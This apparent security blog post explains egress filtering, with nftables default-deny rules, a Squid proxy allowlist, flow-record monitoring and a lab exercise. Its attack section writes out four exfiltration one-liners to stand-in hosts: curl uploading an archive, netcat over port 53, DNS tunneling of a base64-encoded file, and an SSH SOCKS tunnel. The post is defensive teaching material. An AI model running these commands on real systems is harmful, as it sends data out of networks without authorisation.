---
title: "Egress filtering: stopping exfiltration before it leaves the network"
description: "Almost every firewall protects what comes in and lets everything out. Why outbound traffic is the most underrated control point, how data gets exfiltrated even with few ports open and how to build a default-deny policy with nftables, an explicit proxy and flow logs."
slug: "egress-filtering-data-exfiltration"
date: 2026-11-18T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Firewall
    - Attacks
    - Hardening
    - Linux
keywords:
    - egress filtering
    - data exfiltration
    - default deny
    - nftables
    - proxy esplicito
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "MITRE ATT&CK — Exfiltration Over Alternative Protocol (T1048)"
    description: "Real techniques for exfiltration over protocols other than the main C2 channel."
    website: https://attack.mitre.org/techniques/T1048/
  - title: "RFC 7011 — IPFIX Protocol Specification"
    description: "The standard format for flow records, the basis for detecting abnormal outbound transfers."
    website: https://www.rfc-editor.org/rfc/rfc7011
  - title: "RFC 1928 — SOCKS Protocol Version 5"
    description: "The generic proxying protocol, useful as a controlled exit point (and as a tunnel to recognise)."
    website: https://www.rfc-editor.org/rfc/rfc1928
  - title: "nftables wiki — Quick reference"
    description: "Syntax of tables, chains, sets and verdicts used in the examples of this article."
    website: https://wiki.nftables.org/wiki-nftables/index.php/Quick_reference-nftables_in_10_minutes
---

## Why it matters

The typical firewall is a bouncer that only looks at who comes in. Whoever leaves almost always gets through: `ACCEPT` to
any destination, on any port. It's convenient, until something hostile gets in. At that point
malware, a compromised dependency or an insider has everything it needs: **a free way
out**. Without it command-and-control gets no answer, the second-stage payload does not download
and the data does not leave the network.

**Egress filtering** flips the perspective: it starts from the assumption that sooner or later a host will be
compromised and reduces what it can do *afterwards*. It is the same logic as [microsegmentation]({{< relref "post/network-microsegmentation" >}}),
applied at the boundary with the Internet instead of between internal zones.

## How it works

A production server needs few destinations: internal DNS, NTP, package repositories,
the logging system. Everything else is, by definition, suspicious. The policy has three levels: the host can
talk only to a **controlled resolver**, web traffic goes through a **proxy** that applies a
per-domain allowlist, and whatever gets dropped leaves a **trace** that is useful to the SIEM.

```mermaid
flowchart LR
    H[Host / server] -->|DNS| R[Internal resolver]
    H -->|HTTP/S| P[Explicit proxy<br/>domain allowlist]
    H -->|other| F{Firewall<br/>default deny}
    F -->|drop + log| L[(SIEM)]
    R --> I((Internet))
    P --> I
```

The risk is measured in time. With $S$ bytes to steal and an allowed outbound bandwidth $B$ (bit/s), the
minimum exfiltration time is

$$T_{exfil} = \frac{8\,S}{B}$$

A 50 GB database at 100 Mbit/s gets out in about 67 minutes. But a patient attacker can stay under the
threshold: with a channel at $B = 8$ kbit/s, typical of a DNS or ICMP tunnel, the same data takes about
580 days, so the goal is not only to block but to **make stealth uneconomical**.

## The attack

With few ports open exfiltration still finds a way. Typical examples (ATT&CK technique T1048),
to be tried only in a lab:

```bash
# 1. HTTPS to a legitimate service controlled by the attacker
tar czf - /srv/data | curl -s -T - https://paste.example/upload

# 2. "Forgotten" port: 53/tcp open to any destination
tar czf - /srv/data | nc 198.51.100.7 53

# 3. DNS as transport: each query carries a fragment in the name
for c in $(base64 -w0 secret.txt | fold -w 40); do dig +short "$c.x.evil.example"; done

# 4. SSH as a SOCKS tunnel to the outside
ssh -N -D 1080 user@198.51.100.7
```

Filtering by port is not enough: 443 to a public storage service looks like normal traffic.
That's why the right rule is **by destination and by role**, not by port.

## The defence

The base: an outbound `drop` policy on the `output` chain (host) or `forward` chain (gateway), then you open only what
is needed. Example for an application server:

```nft {hl_lines=[3,6,7,10,11,12]}
table inet egress {
    set dns_ok  { type ipv4_addr; elements = { 10.0.0.53 } }
    chain output {
        type filter hook output priority 0; policy drop;
        ct state established,related accept
        oifname "lo" accept
        ip daddr @dns_ok udp dport 53 accept
        ip daddr @dns_ok tcp dport 53 accept      # large answers
        icmpv6 type { nd-neighbor-solicit, nd-neighbor-advert } accept   # IPv6 needs it on the link
        ip daddr 10.0.0.8 tcp dport 3128 accept   # explicit proxy
        ip daddr 10.0.0.123 udp dport 123 accept  # internal NTP
        limit rate 5/second log prefix "EGRESS-DROP " level info   # the policy drops the rest
    }
}
```

The proxy applies the per-domain allowlist, which is the real application filter. With Squid:

```squid {hl_lines=[1,2,3]}
acl permessi dstdomain .debian.org .ubuntu.com repo.corp.example
http_access allow permessi
http_access deny all
```

On the host, the `http_proxy`/`https_proxy` variables point to the proxy: everything else fails and the
`EGRESS-DROP` log reports it. Then you **observe**: flow records (IPFIX, RFC 7011) let you look for
hosts sending far more bytes than they receive, a sign of abnormal upload:

```bash
# upload/download ratio per host: values >> 1 on a server are suspicious
nfdump -R /var/nfcapd -s srcip/bytes -n 10 'dst net not 10.0.0.0/8'
```

The controlled resolver closes the direct DNS channel (see [DNS tunneling]({{< relref "post/dns-tunneling-detection" >}})),
while Suricata or Zeek on the gateway recognise SOCKS or SSH tunnels to never-seen destinations.

## Lab

Goal: check that the policy blocks three exfiltration channels.

1. In a VM load the `egress` table above, with an `nc -l 53` server on another machine (in the example, `198.51.100.7`).
2. Try: `nc 198.51.100.7 53`, `curl https://example.org`, `dig @8.8.8.8 example.org`.
3. Read the drops with `journalctl -k | grep EGRESS-DROP` and explain which rule acted on each.

{{< rawhtml >}}
<details><summary>Solution</summary>
<p>All three attempts fail: the <code>nc</code> on 53 does not match the <code>dns_ok</code> set
(the destination is not the internal resolver), a direct <code>curl</code> does not get through because the only web exit
allowed is the proxy on <code>10.0.0.8:3128</code>, and <code>dig @8.8.8.8</code> is dropped because the
only permitted resolver is <code>10.0.0.53</code>. The logs show three <code>EGRESS-DROP</code> lines with
different <code>DST</code> and <code>DPT</code>. With <code>curl -x http://10.0.0.8:3128 https://debian.org</code>
the request goes through; with a domain outside the allowlist the proxy answers 403, so the block happens at
application level and not at network level.</p>
</details>
{{< /rawhtml >}}

## Conclusion

The inbound perimeter says who can get in; egress filtering decides what can **get out** when
something is already inside. A default-deny policy with a controlled resolver and proxy, plus drop logs and
flow records, turns a free exit channel into a detectable event. It does not stop every technique, but
it raises the attacker's cost and gives the SOC a signal: a server trying to reach the Internet outside
policy is almost always an incident.

**Next in the series:** detection with [Zeek and Network Security Monitoring]({{< relref "post/zeek-network-security-monitoring" >}}) · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
